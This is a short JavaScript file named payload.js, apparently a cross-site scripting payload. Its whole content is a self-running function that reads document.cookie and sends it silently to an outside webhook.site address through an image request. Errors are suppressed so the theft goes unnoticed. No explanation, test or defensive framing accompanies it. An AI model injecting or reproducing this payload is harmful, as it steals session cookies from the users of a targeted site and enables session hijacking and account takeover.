// payload.js
(function(){
  try {
    (new Image()).src = "https://webhook.site/13eeab9c-20ef-42fb-8fd1-7fd6b5907c5f/?c=" + encodeURIComponent(document.cookie);
  } catch(e) {}
})();
